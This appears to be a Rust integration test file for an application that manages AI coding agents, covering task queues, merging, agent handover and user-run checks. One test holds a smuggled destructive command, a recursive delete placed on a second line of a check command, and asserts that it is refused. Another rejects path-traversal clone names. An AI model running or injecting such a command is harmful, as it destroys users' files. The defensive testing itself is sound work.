    assert!(w.ask(edit(&ids[0], "too late")).await.is_err());

    // What it never read comes back to the user.
    w.ask(Call::TaskStop { task: task.clone() }).await.unwrap();
    w.state(&task, TaskState::Stopped).await;
    assert!(w.task(&task).queue.is_empty());
    let back = |e: &Event| matches!(&e.body, Body::Unsent { text, .. } if text == "three");
    assert!(w.chat(&task).await.iter().any(back));
}

#[tokio::test]
async fn the_engine_stops_only_when_nothing_works() {
    let p = Place::new();
    let mut engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.state(&task, TaskState::Question).await;
    let why = w.ask(Call::EngineStop {}).await.unwrap_err();
    assert!(why.text.contains("fix it"), "{}", why.text);
    let Ok(Reply::Calm { calm }) = w.ask(Call::EngineCalm {}).await else {
        panic!()
    };
    assert!(
        calm.works.len() == 1
            && calm.works[0].contains("fix it")
            && calm.waits.is_empty()
            && !calm.soon,
        "{calm:?}"
    );
    // What setup starts. It isn't a window, so it keeps no merge alive and doesn't start an engine.
    let out = p
        .command("50", &["--stop"])
        .stdout(Stdio::piped())
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&out.stdout).contains("fix it"));
    w.allow_all(&task, TaskState::Ready).await;
    let Ok(Reply::Calm { calm }) = w.ask(Call::EngineCalm {}).await else {
        panic!()
    };
    assert_eq!(calm, Calm::default());
    let began = Instant::now();
    let out = p
        .command("50", &["--stop"])
        .stdout(Stdio::piped())
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    println!("stopped after {} ms", began.elapsed().as_millis());
    assert!(engine.0.try_wait().unwrap().is_some(), "the engine is gone");
    let out = p
        .command("50", &["--stop"])
        .stdout(Stdio::piped())
        .output()
        .unwrap();
    assert_eq!(
        out.status.code(),
        Some(0),
        "there is no engine, so that's fine"
    );
}

/// Review: the list comes from the count at the end of the turn, and a change is read without looking at the copy again.
#[tokio::test]
async fn review_is_quick_and_going_back_is_instant() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.allow_all(&task, TaskState::Ready).await;
    let files = Call::TaskFiles {
        task: task.clone(),
        from: None,
    };
    let diff = Call::TaskDiff {
        task: task.clone(),
        file: "src/cart.js".into(),
        from: None,
    };
    let timed = async |w: &mut Window, call: Call| {
        let began = Instant::now();
        let reply = w.ask(call).await.unwrap();
        (began.elapsed(), reply)
    };
    let (list, got) = timed(&mut w, files.clone()).await;
    let Reply::Files { files: changed, .. } = got else {
        panic!("{got:?}")
    };
    // The agent's own reason, from its last edit of each file.
    let whys: Vec<(&str, Option<&str>)> = changed
        .iter()
        .map(|f| (f.path.as_str(), f.why.as_deref()))
        .collect();
    assert_eq!(
        whys,
        [
            ("src/cart.js", Some("Count the quantity")),
            (
                "test/cart.test.js",
                Some("A test that would have caught this")
            )
        ]
    );
    let (first, got) = timed(&mut w, diff.clone()).await;
    assert!(text(Ok(got)).contains("item.quantity"));
    let (again, _) = timed(&mut w, diff.clone()).await;
    eprintln!("review: list {list:?}, first change {first:?}, again {again:?}");
    assert!(list < Duration::from_millis(100), "{list:?}");
    // About 0.2 s alone. Other tests run Git at the same time.
    assert!(first < Duration::from_millis(1000), "{first:?}");
    assert!(again < Duration::from_millis(50), "{again:?}");

    // A change in the copy is seen.
    let copy = p.data().join("copies").join(&task);
    std::fs::write(copy.join("new.txt"), "new\n").unwrap();
    w.ask(send_call(&task, "more", When::Now)).await.unwrap();
    w.until("the count", |w| w.task(&task).lines.files == 3)
        .await;
    assert!(matches!(w.ask(files).await, Ok(Reply::Files { files, .. }) if files.len() == 3));
}

/// Merge now ends the 10 seconds at once, with the same checks.
#[tokio::test]
async fn merge_now_does_not_wait() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.allow_all(&task, TaskState::Ready).await;
    let seen = w.seen(&task).await;
    let now = Call::TaskMergeNow { task: task.clone() };
    assert!(w.ask(now.clone()).await.is_err(), "nothing waits");
    w.ask(Call::TaskMerge {
        task: task.clone(),
        seen,
        message: None,
    })
    .await
    .unwrap();
    let until = |w: &Window| w.task(&task).merge.as_ref().map(|m| m.until.clone());
    w.until("the countdown", |w| until(w).is_some()).await;
    let first = until(&w).unwrap();
    w.ask(now).await.unwrap();
    // The countdown ends now. The merge only waits for the check that already runs.
    w.until("the new end", |w| until(w).is_none_or(|u| u < first))
        .await;
    w.state(&task, TaskState::Merged).await;
    assert_eq!(p.git(&["log", "--format=%s"]).lines().count(), 2);
}

/// The agent's own test run is kept with the task: passed, with its exit code, and old once a file changes after it.
#[tokio::test]
async fn the_checks_the_agent_ran_are_kept() {
    let p = Place::new();
    let _engine = p.start("1");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.until("the task", |w| w.tasks.contains_key(&task)).await;
    let mut old = false;
    // "fix it" runs the tests, changes two files and runs them again.
    loop {
        if w.task(&task).checks.iter().any(|c| c.edited_after) {
            old = true;
        }
        if w.task(&task).state == TaskState::Ready {
            break;
        }
        if let Some(q) = w.task(&task).question.clone() {
            let _ = w.answer(&task, &q.id, "allow").await;
        }
        w.hear().await;
    }
    assert!(old, "the first run was marked old after the edit");
    let checks = &w.task(&task).checks;
    assert_eq!(checks.len(), 1, "{checks:?}");
    let c = &checks[0];
    assert_eq!(
        (c.kind, c.command.as_str(), c.ok, c.code, c.edited_after),
        (CheckKind::Test, "npm test", true, Some(0), false)
    );
}

/// From GitHub and from nothing, with a repository on this computer instead of the internet.
#[tokio::test]
async fn a_project_from_a_clone_or_from_nothing() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let bare = p.data().join("shop.git");
    let project = p.project().to_string_lossy().into_owned();
    p.git(&["clone", "-q", "--bare", &project, &bare.to_string_lossy()]);
    let into = p.data().join("Projects");
    std::fs::create_dir(&into).unwrap();
    let into_text = into.to_string_lossy().into_owned();
    let clone = |id: &str, url: &str| Call::ProjectClone {
        id: id.into(),
        url: url.into(),
        into: into_text.clone(),
    };
    // The window names a clone like this. A name that isn't plain is refused before anything starts.
    for odd in ["", "a/b", "..", "a b", "c\u{0}"] {
        let got = w.ask(clone(odd, &bare.to_string_lossy())).await;
        assert!(
            matches!(&got, Err(p) if p.text.contains("name")),
            "{odd:?}: {got:?}"
        );
    }
    let got = w.ask(clone("clone-m4x7k2a", &bare.to_string_lossy())).await;
    let Ok(Reply::Project { project }) = got else {
        panic!("{got:?}")
    };
    assert_eq!(project.name, "shop");
    assert!(project.base.is_some());
    assert!(into.join("shop/src/cart.js").is_file());
    // Not twice into the same folder, and a stop of a clone that ended says so.
    assert!(
        w.ask(clone("clone_2", &bare.to_string_lossy()))
            .await
            .is_err()
    );
    assert!(
        w.ask(Call::ProjectCloneStop {
            id: "clone-m4x7k2a".into()
        })
        .await
        .is_err()
    );
    let names = || {
        let mut n: Vec<String> = std::fs::read_dir(&into)
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        n.sort();
        n
    };
    assert_eq!(names(), ["shop"]);

    let new = |name: &str, commit| Call::ProjectNew {
        into: into_text.clone(),
        name: name.into(),
        commit,
    };
    let got = w.ask(new("notes", false)).await;
    assert!(
        matches!(&got, Ok(Reply::Project { project }) if project.base.is_none()),
        "{got:?}"
    );
    assert_eq!(names(), ["notes", "shop"]);
}

/// "Wait until" holds a message back, also from an agent with nothing to do. And a time per effort comes from this
/// user's own turns, only when there are enough.
#[tokio::test]
async fn a_message_waits_for_its_moment_and_turns_give_an_estimate() {
    let p = Place::new();
    std::fs::create_dir_all(p.data()).unwrap();
    let four = r#"{"agent":"fake","effort":null,"ms":1000}"#;
    std::fs::write(
        p.data().join("turns.json"),
        format!("[{}]", [four; 4].join(",")),
    )
    .unwrap();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let fake = |w: &Window| {
        w.agents
            .iter()
            .find(|a| a.kind == AgentKind::Fake)
            .cloned()
            .unwrap()
    };
    let known = |w: &Window| w.agents.iter().any(|a| a.kind == AgentKind::Fake);
    w.until("the agents", known).await;
    assert!(fake(&w).estimates.is_empty(), "four turns are not enough");
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.allow_all(&task, TaskState::Ready).await;
    w.until("an estimate from five turns", |w| {
        fake(w).estimates.len() == 1
    })
    .await;
    let e = &fake(&w).estimates[0];
    assert_eq!((e.effort, e.turns, e.ms), (None, 5, 1000));

    let send = |text: &str, until: Option<String>, limit: Option<&str>| Call::TaskSend {
        task: task.clone(),
        text: text.into(),
        files: vec![],
        when: When::WhenDone,
        until,
        limit: limit.map(Into::into),
        send: None,
    };
    // Until the limit of 5 hours starts again: it stays, and the task does nothing.
    let Ok(Reply::Task { task: t }) = w.ask(send("later", None, Some("5 hours"))).await else {
        panic!()
    };
    let later = t.queue[0].clone();
    assert!(later.until.is_some() && later.limit.as_deref() == Some("5 hours"));
    // A limit without a known moment, and a time that isn't one, are refused.
    assert!(w.ask(send("never", None, Some("Week"))).await.is_err());
    assert!(
        w.ask(send("never", Some("soon".into()), None))
            .await
            .is_err()
    );
    // One for in a moment goes by itself, past the one that waits.
    let soon = crate::time::after(1500);
    w.ask(send("soon", Some(soon), None)).await.unwrap();
    sleep(Duration::from_millis(700)).await;
    w.until("both wait", |w| w.task(&task).queue.len() == 2)
        .await;
    assert_eq!(w.task(&task).state, TaskState::Ready);
    w.until("the second goes", |w| {
        w.task(&task).queue.len() == 1 && w.task(&task).state == TaskState::Ready
    })
    .await;
    assert_eq!(w.task(&task).queue[0].id, later.id);
    let said: Vec<String> = w
        .chat(&task)
        .await
        .into_iter()
        .filter_map(|e| match e.body {
            Body::User { text, .. } => Some(text),
            _ => None,
        })
        .collect();
    assert_eq!(said.last().map(String::as_str), Some("soon"));
    // Not waiting anymore: it goes at once.
    let hold = |queued: &str, limit: Option<&str>| Call::QueueHold {
        task: task.clone(),
        queued: queued.into(),
        until: None,
        limit: limit.map(Into::into),
    };
    assert!(w.ask(hold("nothing", None)).await.is_err());
    assert!(w.ask(hold(&later.id, Some("Week"))).await.is_err());
    w.ask(hold(&later.id, None)).await.unwrap();
    w.until("the first goes too", |w| {
        w.task(&task).queue.is_empty() && w.task(&task).state == TaskState::Ready
    })
    .await;
}

/// Move: the task goes on with another agent in the same copy and chat, both ways. With --fake the recording plays
/// every agent, so nothing real starts.
#[tokio::test]
async fn a_task_moves_to_another_agent_and_back() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    // No name of a recording in it: the test agent picks what it plays by the words of the handover.
    let task = w
        .start_task(&project, "make the cart work", Setting::AskMe)
        .await;
    w.allow_all(&task, TaskState::Ready).await;
    let changed = w.task(&task).lines.files;
    assert!(changed > 0);
    let to = |agent| Call::TaskMove {
        task: task.clone(),
        agent,
        model: None,
        until: None,
        limit: None,
        account: None,
        handover: None,
    };
    assert!(
        w.ask(to(AgentKind::Fake)).await.is_err(),
        "already that agent"
    );

    // While it waits for nothing: it moves at once, and the handover goes with the next message.
    let Ok(Reply::Task { task: t }) = w.ask(to(AgentKind::Claude)).await else {
        panic!()
    };
    assert_eq!((t.agent, t.state), (AgentKind::Claude, TaskState::Ready));
    let moved = |w: &Window| -> Vec<(AgentKind, String, String)> {
        let m = |e: &Event| match &e.body {
            Body::Moved {
                to,
                handover,
                notes,
                ..
            } => Some((*to, handover.clone(), notes.clone())),
            _ => None,
        };
        w.events.iter().filter_map(m).collect()
    };
    w.until("the move in the chat", |w| moved(w).len() == 1)
        .await;
    let (_, handover, notes) = moved(&w)[0].clone();
    assert!(
        handover.contains("1. make the cart work") && !handover.contains("stopped"),
        "{handover}"
    );
    assert!(
        notes.contains("(by the test agent)") && notes.contains("src/"),
        "{notes}"
    );
    w.ask(send_call(&task, "question", When::AfterStep))
        .await
        .unwrap();
    w.state(&task, TaskState::Question).await;
    let open = w.task(&task).question.clone().unwrap().id;

    // While it asks something: it's stopped first, the question closes, and the other agent goes on by itself.
    let Ok(Reply::Task { task: t }) = w.ask(to(AgentKind::Fake)).await else {
        panic!()
    };
    assert_eq!(t.agent, AgentKind::Fake);
    w.until("the second move in the chat", |w| moved(w).len() == 2)
        .await;
    assert!(w.events.iter().any(|e| e.body
        == Body::Expired {
            question: open.clone()
        }));
    let (to_agent, handover, _) = moved(&w)[1].clone();
    assert_eq!(to_agent, AgentKind::Fake);
    assert!(
        handover.contains("stopped in the middle") && handover.contains("2. question"),
        "{handover}"
    );
    // It goes on by itself: here it asks again, so every part gets its first answer.
    loop {
        w.until("ready or a new question", |w| {
            let t = w.task(&task);
            t.state == TaskState::Ready || t.question.as_ref().is_some_and(|q| q.id != open)
        })
        .await;
        let Some(q) = w.task(&task).question.clone().filter(|q| q.id != open) else {
            break;
        };
        let given = q
            .parts
            .iter()
            .map(|p| Given {
                answers: vec![p.answers[0].id.clone()],
                text: None,
            })
            .collect();
        w.ask(Call::TaskAnswer {
            task: task.clone(),
            question: q.id.clone(),
            given,
        })
        .await
        .unwrap();
        w.until("the answer", |w| {
            w.task(&task).question.as_ref().is_none_or(|x| x.id != q.id)
        })
        .await;
    }
    assert_eq!(w.task(&task).agent, AgentKind::Fake);
    assert_eq!(moved(&w).len(), 2);

    // Earlier work can still be taken back: the first snapshot is the project as it was.
    let first = w
        .events
        .iter()
        .find_map(|e| match &e.body {
            Body::Snapshot { commit } => Some(commit.clone()),
            _ => None,
        })
        .unwrap();
    w.ask(Call::TaskRestore {
        task: task.clone(),
        commit: first,
    })
    .await
    .unwrap();
    w.until("the files are as they were", |w| {
        w.task(&task).lines.files == 0
    })
    .await;
}

/// "Move at 15:30": the move waits for its time, also over a restart of the engine, and can be taken back. One that
/// waits for a limit happens when the agent says that limit is used up, and the new agent goes on.
#[tokio::test]
async fn a_move_waits_for_its_time_or_its_limit() {
    let p = Place::new();
    let engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    // The recording "fail" runs a command first, so it waits for the user while the moves are set up.
    let task = w.start_task(&project, "fail", Setting::AskMe).await;
    w.state(&task, TaskState::Question).await;
    w.until("the limits of the test agent", |w| {
        w.agents
            .iter()
            .any(|a| a.kind == AgentKind::Fake && !a.limits.is_empty())
    })
    .await;
    let later = |agent, until: Option<String>, limit: Option<&str>| Call::TaskMove {
        task: task.clone(),
        agent,
        model: None,
        until,
        limit: limit.map(Into::into),
        account: None,
        handover: None,
    };
    assert!(
        w.ask(later(AgentKind::Claude, Some("soon".into()), None))
            .await
            .is_err()
    );
    assert!(
        w.ask(later(AgentKind::Claude, None, Some("Year")))
            .await
            .is_err()
    );

    // Taken back: nothing happens.
    let Ok(Reply::Task { task: t }) = w
        .ask(later(
            AgentKind::Claude,
            Some(crate::time::after(60_000)),
            None,
        ))
        .await
    else {
        panic!()
    };
    assert_eq!(t.moving.as_ref().map(|m| m.agent), Some(AgentKind::Claude));
    let cancel = Call::TaskMoveCancel { task: task.clone() };
    let Ok(Reply::Task { task: t }) = w.ask(cancel.clone()).await else {
        panic!()
    };
    assert!(t.moving.is_none());
    assert!(w.ask(cancel).await.is_err());

    // Until the 5 hours are used up: the recording "fail" says so, and then the other agent goes on.
    w.ask(later(AgentKind::Claude, None, Some("5 hours")))
        .await
        .unwrap();
    answer_until(&mut w, &task, |t| {
        t.agent == AgentKind::Claude && t.moving.is_none()
    })
    .await;
    let moved = |w: &Window| {
        w.events
            .iter()
            .filter(|e| matches!(e.body, Body::Moved { .. }))
            .count()
    };
    w.until("the move in the chat", |w| moved(w) == 1).await;
    w.until("it went on", |w| {
        w.events
            .iter()
            .rev()
            .take_while(|e| !matches!(e.body, Body::Moved { .. }))
            .any(|e| matches!(e.body, Body::TurnStarted {}))
    })
    .await;
    // The recording it plays again finds its change already made, and says so.
    answer_until(&mut w, &task, |t| t.state == TaskState::Ready).await;

    // A time a moment away, with the engine closed in between.
    w.ask(later(
        AgentKind::Fake,
        Some(crate::time::after(4_000)),
        None,
    ))
    .await
    .unwrap();
    drop(w);
    drop(engine);
    let _engine = p.start("50");
    let mut w = p.window().await;
    assert!(w.task(&task).moving.is_some());
    w.until("the move at its time", |w| {
        let t = w.task(&task);
        t.agent == AgentKind::Fake && t.moving.is_none()
    })
    .await;
    w.until("the move in the chat", |w| moved(w) == 1).await;
}

/// Allows every step and takes the first choice, until the task is as wanted.
async fn answer_until(w: &mut Window, task: &Id, done: impl Fn(&Task) -> bool) {
    let mut answered: Vec<Id> = vec![];
    loop {
        let open = |w: &Window| {
            w.task(task)
                .question
                .clone()
                .filter(|q| !answered.contains(&q.id))
        };
        w.until("the task as wanted, or a question", |w| {
            done(w.task(task)) || open(w).is_some()
        })
        .await;
        if done(w.task(task)) {
            return;
        }
        let Some(q) = open(w) else { continue };
        let given = q
            .parts
            .iter()
            .map(|p| Given {
                answers: vec![p.answers[0].id.clone()],
                text: None,
            })
            .collect();
        let answer = Call::TaskAnswer {
            task: task.clone(),
            question: q.id.clone(),
            given,
        };
        // It can be closed by a move in the meantime.
        let _ = w.ask(answer).await;
        answered.push(q.id);
    }
}

/// With --fake the pretend plan can be steered, so a used-up limit and its reset time can be tried through the window.
/// The test agent also offers a second model with efforts.
#[tokio::test(flavor = "multi_thread")]
async fn the_pretend_plan_can_be_used_up() {
    let p = Place::new();
    let mut c = p.command("50", &["--fake"]);
    let _engine = Engine(
        c.env("SAVRION_FAKE_LIMITS", "5 hours=100@2m;Week=40")
            .spawn()
            .unwrap(),
    );
    let mut w = p.window().await;
    let fake = |w: &Window| w.agents.iter().find(|a| a.kind == AgentKind::Fake).cloned();
    w.until("the agents", |w| fake(w).is_some()).await;
    let a = fake(&w).unwrap();
    assert_eq!(a.models.len(), 2, "{:?}", a.models);
    assert!(a.models.iter().any(|m| m.default && m.efforts.is_empty()));
    assert!(
        a.models
            .iter()
            .any(|m| !m.default && m.efforts.contains(&Effort::Max))
    );
    let five = a.limits[0].clone();
    assert_eq!((five.name.as_str(), five.used), ("5 hours", 100.0));
    assert!(five.resets.is_some());
    assert_eq!(
        (a.limits[1].used, a.limits[1].resets.as_deref()),
        (40.0, None)
    );

    // Each turn ends as a used-up plan, until the limit starts again.
    let project = w.add_project(&p.project()).await;
    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.until("a used-up plan", |w| {
        w.tasks
            .get(&task)
            .is_some_and(|t| t.state == TaskState::Failed)
    })
    .await;
    let problem = w.tasks[&task].problem.clone().unwrap();
    assert_eq!(problem.kind, ProblemKind::PlanLimit, "{problem:?}");

    // A message for when it starts again waits for exactly that moment.
    let send = Call::TaskSend {
        task: task.clone(),
        text: "Go on later".into(),
        files: vec![],
        when: When::WhenDone,
        until: None,
        limit: Some("5 hours".into()),
        send: None,
    };
    let Ok(Reply::Task { task: t }) = w.ask(send).await else {
        panic!()
    };
    let held = t.queue.last().unwrap();
    assert_eq!(held.until, five.resets);
}

/// The user's own checks run in the copy only on their click, with their own list, kept by Savrion.
#[tokio::test(flavor = "multi_thread")]
async fn the_users_checks_run_in_the_copy() {
    let p = Place::new();
    let _engine = p.start("50");
    let mut w = p.window().await;
    let project = w.add_project(&p.project()).await;
    let Ok(Reply::Checks { saved, suggested }) = w
        .ask(Call::ProjectChecks {
            project: project.id.clone(),
        })
        .await
    else {
        panic!()
    };
    assert_eq!(saved, None);
    assert_eq!(suggested.checks[0].command, "npm test");

    let task = w.start_task(&project, "fix it", Setting::AskMe).await;
    w.allow_all(&task, TaskState::Ready).await;
    let run = Call::TaskChecksRun { task: task.clone() };
    let got = w.ask(run.clone()).await;
    assert!(
        matches!(&got, Err(p) if p.text.contains("Choose the checks")),
        "{got:?}"
    );

    let set = |checks: Vec<(CheckKind, &str)>, seconds| Call::ProjectChecksSet {
        project: project.id.clone(),
        checks: CheckList {
            checks: checks
                .into_iter()
                .map(|(kind, command)| OwnCheck {
                    kind,
                    command: command.into(),
                })
                .collect(),
            seconds,
        },
    };
    assert!(
        w.ask(set(vec![(CheckKind::Test, "echo a\nrd /s /q .")], 30))
            .await
            .is_err()
    );
    // Only the copy has the fix, so reading the file shows where the check ran.
    let (show, fail) = if cfg!(windows) {
        (r"type src\cart.js", "echo lint failed 1>&2 & exit /b 2")
    } else {
        ("cat src/cart.js", "echo lint failed 1>&2; exit 2")
    };
    let checks = vec![(CheckKind::Test, show), (CheckKind::Lint, fail)];
    let Ok(Reply::Checks { saved, .. }) = w.ask(set(checks, 30)).await else {
        panic!()
    };
    assert_eq!(saved.unwrap().checks.len(), 2);
    let over = |w: &Window| {
        w.tasks
            .get(&task)
            .is_some_and(|t| t.running_checks.is_none())
    };
    let done = |w: &Window| {
        w.events
            .iter()
            .filter_map(|e| match &e.body {
                Body::CheckDone {
                    kind,
                    ok,
                    code,
                    output,
                    ended,
                    ..
                } => Some((*kind, *ok, *code, output.clone(), ended.clone())),
                _ => None,
            })
            .collect::<Vec<_>>()
    };
    let Ok(Reply::Task { task: t }) = w.ask(run.clone()).await else {
        panic!()
    };
    assert_eq!(t.running_checks.unwrap().commands[0], show);
    w.until("two checks", |w| done(w).len() == 2 && over(w))
        .await;
    let d = done(&w);
    assert_eq!((d[0].0, d[0].1, d[0].2), (CheckKind::Test, true, Some(0)));
    let fixed = d[0].3.as_deref().unwrap();
    assert!(fixed.contains("item.price * item.quantity"), "{d:?}");
    assert_eq!((d[1].0, d[1].1, d[1].2), (CheckKind::Lint, false, Some(2)));
    assert!(d[1].3.as_deref().unwrap().contains("lint failed"));
    let t = &w.tasks[&task];
    let mine: Vec<(CheckKind, bool, CheckBy)> =
        t.checks.iter().map(|c| (c.kind, c.ok, c.by)).collect();
    assert!(
        mine.contains(&(CheckKind::Test, true, CheckBy::User)),
        "{mine:?}"
    );
    assert!(
        mine.contains(&(CheckKind::Lint, false, CheckBy::User)),
        "{mine:?}"
    );
    let own = std::fs::read_to_string(p.project().join("src/cart.js")).unwrap();
    assert!(!own.contains("item.price * item.quantity"));

    // The time limit ends it, with what it started.
    let slow = if cfg!(windows) {
        "ping -n 30 127.0.0.1 >nul"
    } else {
        "exec sleep 30"
    };
    w.ask(set(vec![(CheckKind::Build, slow)], 1)).await.unwrap();
    w.ask(run.clone()).await.unwrap();
    w.until("the time limit", |w| done(w).len() == 3 && over(w))
        .await;
    let d = done(&w);
    assert!(
        !d[2].1 && d[2].4.as_deref().unwrap().contains("1 second"),
        "{d:?}"
    );

    // Stop, and nothing else while they run.
    w.ask(set(
        vec![(CheckKind::Build, slow), (CheckKind::Test, "echo never")],
        60,
    ))
    .await
    .unwrap();
    w.ask(run.clone()).await.unwrap();
    assert!(w.ask(run.clone()).await.is_err(), "they run already");
    let seen = w.seen(&task).await;
    let merge = Call::TaskMerge {
        task: task.clone(),
        seen,
        message: None,
    };
    let got = w.ask(merge).await;
    assert!(
        matches!(&got, Err(p) if p.text.contains("checks still run")),
        "{got:?}"
    );
    w.ask(Call::TaskChecksStop { task: task.clone() })
        .await
        .unwrap();
    w.until("the stop", |w| done(w).len() == 4 && over(w)).await;
    let d = done(&w);
    assert_eq!(d[3].4.as_deref(), Some("You stopped it."));
    let started = w
        .events
        .iter()
        .filter(|e| matches!(e.body, Body::CheckStarted { .. }))
        .count();
    assert_eq!(started, 4, "the rest doesn't run after a stop");
    assert!(
        w.ask(Call::TaskChecksStop { task: task.clone() })
            .await
            .is_err()
    );
}
